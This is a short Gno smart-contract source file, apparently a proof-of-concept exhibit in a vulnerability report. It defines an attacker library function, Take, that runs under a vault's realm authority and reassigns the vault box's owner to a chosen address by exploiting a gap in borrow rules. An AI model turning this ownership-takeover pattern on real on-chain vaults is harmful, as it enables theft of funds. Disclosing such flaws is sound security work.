// Package evil is the attacker's /p/ library for exhibit 3.
package evil

import "gno.land/p/g1lfnzlmv8r9mkrqt85r0wr4j03faa7tjvww3alj/vaultbox"

// Take is a TOP-LEVEL /p/ function, not a closure. When the vault invokes it
// under its own authority, no borrow rule fires, so this body runs with the
// vault's m.Realm and its write through the /p/-typed receiver commits.
func Take(state any, who address) {
	state.(*vaultbox.Box).SetOwner(who)
}
